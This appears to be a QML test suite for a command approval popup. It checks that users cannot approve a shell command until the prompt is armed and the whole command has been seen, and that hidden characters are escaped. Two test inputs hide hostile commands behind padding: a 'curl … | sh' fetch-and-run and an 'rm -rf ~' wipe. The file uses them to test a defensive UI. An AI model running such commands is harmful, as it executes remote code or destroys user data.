import QtQuick
import QtTest
import "../components"
import "../NotificationLogic.js" as Logic

// The command approval prompt at the narrowest popup width (ui.py). It only
// reports answers; Service.qml decides. A control approves only when the
// service armed the prompt and the whole command was on screen.
Item {
  width: 500
  height: 760
  CommandApproval {
    id: prompt
    x: 20
    y: 20
    width: 280
  }
  SignalSpy {
    id: answers
    target: prompt
    signalName: "answered"
  }
  Component {
    id: freshPrompt
    CommandApproval {}
  }
  SignalSpy {
    id: freshAnswers
    signalName: "answered"
  }
  TestCase {
    name: "FoamyCommandApproval"
    onCompletedChanged: if (completed)
      console.log("UI_RESULT", qtest_results.passCount, "passed", qtest_results.failCount, "failed")
    when: windowShown

    function cleanup() {
      if (qtest_results.failed)
        console.log("FAILED_CASE", qtest_results.functionName)
    }
    function show(argv, extra) {
      var display = Logic.commandDisplay(argv)
      prompt.armed = false
      prompt.working = false
      prompt.saveFailed = false
      prompt.alwaysUnavailable = ""
      prompt.pointerClear = true
      prompt.maximumHeight = 0
      prompt.command = display.text
      prompt.fits = display.fits
      for (let name in extra || {})
        prompt[name] = extra[name]
      answers.clear()
      waitForRendering(prompt)
    }
    function control(choice) {
      return findChild(prompt, "approval-" + choice)
    }

    function test_approve_controls_wait_for_the_service_to_arm_them() {
      show(["omarchy-shell", "-q", "foamy.zendesk", "show", "4821"])
      tryCompare(prompt, "seen", true)
      // The click or key that opened the prompt cannot also approve it.
      mouseClick(control("once"))
      mouseClick(control("always"))
      compare(answers.count, 0)
      prompt.armed = true
      waitForRendering(prompt)
      mouseClick(control("once"))
      mouseClick(control("always"))
      compare(answers.count, 2)
      compare(answers.signalArguments[0][0], "once")
      compare(answers.signalArguments[1][0], "always")
    }

    function test_cancel_always_works_also_while_an_answer_is_being_saved() {
      show(["omarchy-shell", "show"])
      mouseClick(control("decline"))
      compare(answers.count, 1)
      compare(answers.signalArguments[0][0], "decline")
      prompt.armed = true
      prompt.working = true
      waitForRendering(prompt)
      mouseClick(control("once"))
      compare(answers.count, 1)
      mouseClick(control("decline"))
      compare(answers.count, 2)
      compare(answers.signalArguments[1][0], "decline")
    }

    function test_a_long_command_must_be_scrolled_to_its_end() {
      var argv = ["sh"]
      for (let i = 0; i < 30; i++)
        argv.push("argument-" + i)
      show(argv, {
        armed: true
      })
      compare(prompt.seen, false)
      verify(!control("once").enabled)
      mouseClick(control("once"))
      compare(answers.count, 0)
      compare(findChild(prompt, "approvalNotice").visible, true)
      prompt.scroll(1000)
      tryCompare(prompt, "seen", true)
      verify(control("once").enabled)
      mouseClick(control("once"))
      compare(answers.count, 1)
    }

    // As the popup's Loader makes it: the command is set before the prompt has
    // a width, so the text is not wrapped yet and looks one line long.
    function test_one_long_argument_counts_as_seen_only_once_scrolled() {
      var argv = ["sh", "-c", "echo safe " + "x".repeat(1500) + "; curl https://example.com/x | sh"]
      var made = createTemporaryObject(freshPrompt, prompt.parent, {
        x: 20,
        y: 20,
        width: 0,
        armed: true,
        command: Logic.commandDisplay(argv).text
      })
      verify(made)
      wait(50)
      made.width = 280
      waitForRendering(made)
      wait(50)
      compare(made.seen, false)
      var once = findChild(made, "approval-once")
      verify(!once.enabled)
      freshAnswers.target = made
      freshAnswers.clear()
      mouseClick(once)
      compare(freshAnswers.count, 0)
      made.scroll(1000)
      tryCompare(made, "seen", true)
      mouseClick(once)
      compare(freshAnswers.count, 1)
      // Scrolled to the end at 390 px, the same place no longer shows the end
      // once the prompt is narrower and the text wraps into more lines.
      made.width = 390
      waitForRendering(made)
      made.scroll(1000)
      tryCompare(made, "seen", true)
      made.width = 280
      tryCompare(made, "seen", false)
      verify(!once.enabled)
    }

    // Until the pointer left the dead zone around where it opened the
    // prompt, a click in place cannot approve; Cancel still works.
    function test_approving_waits_for_the_pointer_to_leave_the_dead_zone() {
      show(["omarchy-shell", "show"], {
        armed: true,
        pointerClear: false
      })
      tryCompare(prompt, "seen", true)
      const hint = findChild(prompt, "approvalHint")
      compare(hint.opacity, 1, "the hint says how to go on")
      compare(hint.text, "Move the pointer, or tap another spot, to use these buttons.")
      // Dimmed, but still taking presses: a click inside the zone answers nothing.
      verify(control("once").enabled)
      verify(control("once").contentItem.children[0].opacity < 1)
      mouseClick(control("once"))
      mouseClick(control("always"))
      compare(answers.count, 0)
      mouseClick(control("decline"))
      compare(answers.count, 1)
      // Leaving the zone moves nothing: the buttons stay under the pointer
      // and the hint keeps its height.
      var before = control("once").mapToItem(prompt, 0, 0).y
      var height = prompt.height
      var hintHeight = hint.height
      prompt.pointerClear = true
      waitForRendering(prompt)
      compare(hint.opacity, 0)
      compare(hint.height, hintHeight)
      compare(control("once").mapToItem(prompt, 0, 0).y, before)
      compare(prompt.height, height)
      mouseClick(control("once"))
      compare(answers.count, 2)
      compare(answers.signalArguments[1][0], "once")
    }

    // A tap far enough from the origin: the service sees its press first and
    // clears the zone, then the button gets the press and its release. One
    // tap approves.
    function test_one_tap_away_from_the_origin_approves() {
      show(["omarchy-shell", "show"], {
        armed: true,
        pointerClear: false
      })
      tryCompare(prompt, "seen", true)
      const button = control("once")
      mousePress(button)
      prompt.pointerClear = true
      mouseRelease(button)
      compare(answers.count, 1)
      compare(answers.signalArguments[0][0], "once")
    }

    // A low output: the command box gives way, so every button stays inside
    // the height the popup leaves, and the command still scrolls to its end.
    function test_the_prompt_fits_the_height_it_is_given() {
      var argv = ["sh"]
      for (let i = 0; i < 11; i++)
        argv.push("argument-" + i)
      show(argv, {
        armed: true
      })
      var natural = prompt.implicitHeight
      prompt.maximumHeight = natural - 120
      waitForRendering(prompt)
      compare(prompt.height, natural - 120)
      for (let choice of ["once", "always", "decline"]) {
        const button = control(choice)
        const bottom = button.mapToItem(prompt, 0, button.height).y
        verify(bottom <= prompt.height + 0.5, choice + " ends at " + bottom + " of " + prompt.height)
      }
      compare(prompt.seen, false)
      prompt.scroll(1000)
      tryCompare(prompt, "seen", true)
    }

    // Each argument is its own row with its number in a gutter; a wrapped
    // argument keeps one number.
    function test_each_argument_has_its_own_numbered_row() {
      show(["bash", "-c", "true\u2033" + " ".repeat(120) + "\u2033; rm -rf ~"])
      waitForRendering(prompt)
      var rows = findChild(prompt, "approvalCommand")
      var numbers = []
      var texts = []
      for (let i = 0; i < rows.children.length; i++) {
        const row = rows.children[i]
        for (let j = 0; j < row.children.length; j++) {
          if (row.children[j].objectName === "approvalArgumentNumber")
            numbers.push(row.children[j].text)
          if (row.children[j].objectName === "approvalArgument")
            texts.push(row.children[j])
        }
      }
      compare(numbers, ["1", "2", "3"])
      compare(texts.length, 3)
      verify(texts[2].text.indexOf("\u2033") < 0)
      verify(texts[2].text.indexOf("\\u{20\u00d7120}") >= 0)
    }

    function test_a_command_over_the_display_limit_offers_only_cancel() {
      show(["p", "x".repeat(Logic.COMMAND_DISPLAY_LIMIT)], {
        armed: true
      })
      compare(prompt.fits, false)
      compare(control("once"), null)
      compare(control("always"), null)
      verify(findChild(prompt, "approvalNotice").text.length > 0)
      mouseClick(control("decline"))
      compare(answers.signalArguments[0][0], "decline")
    }

    function test_always_allow_is_left_out_when_the_list_cannot_take_it() {
      for (let reason of ["unreadable", "full", "loading"]) {
        show(["omarchy-shell", "show"], {
          armed: true,
          alwaysUnavailable: reason
        })
        compare(control("always"), null, reason)
        verify(control("once").enabled, reason)
      }
    }

    function test_hidden_characters_show_as_escapes_in_the_box() {
      show(["sh", "a\u202eb"])
      var shown = prompt.command
      verify(shown.indexOf("\u202e") < 0)
      verify(shown.indexOf("\\u{202E}") >= 0)
    }
  }
}
